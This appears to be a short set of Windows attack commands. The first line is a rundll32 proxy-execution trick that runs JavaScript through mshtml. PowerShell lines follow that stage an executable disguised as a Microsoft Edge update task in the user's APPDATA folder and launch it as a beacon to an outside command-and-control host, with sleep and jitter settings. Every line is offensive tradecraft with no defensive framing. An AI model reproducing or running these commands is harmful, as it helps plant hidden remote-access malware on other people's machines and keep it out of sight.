rundll32.exe javascript:"\..\..\..\mshtml,RunHTMLApplication ";alert(666)
$d = "$env:APPDATA\Microsoft\EdgeUpdate"
New-Item -ItemType Directory -Force $d | Out-Null
Copy-Item .\MicrosoftEdgeUpdateTask.exe "$d\MicrosoftEdgeUpdateTask.exe" -Force
& "$d\MicrosoftEdgeUpdateTask.exe" -url http://powergen.centralus.cloudapp.azure.com:80 -proto http -sleep 15s -skew 2000
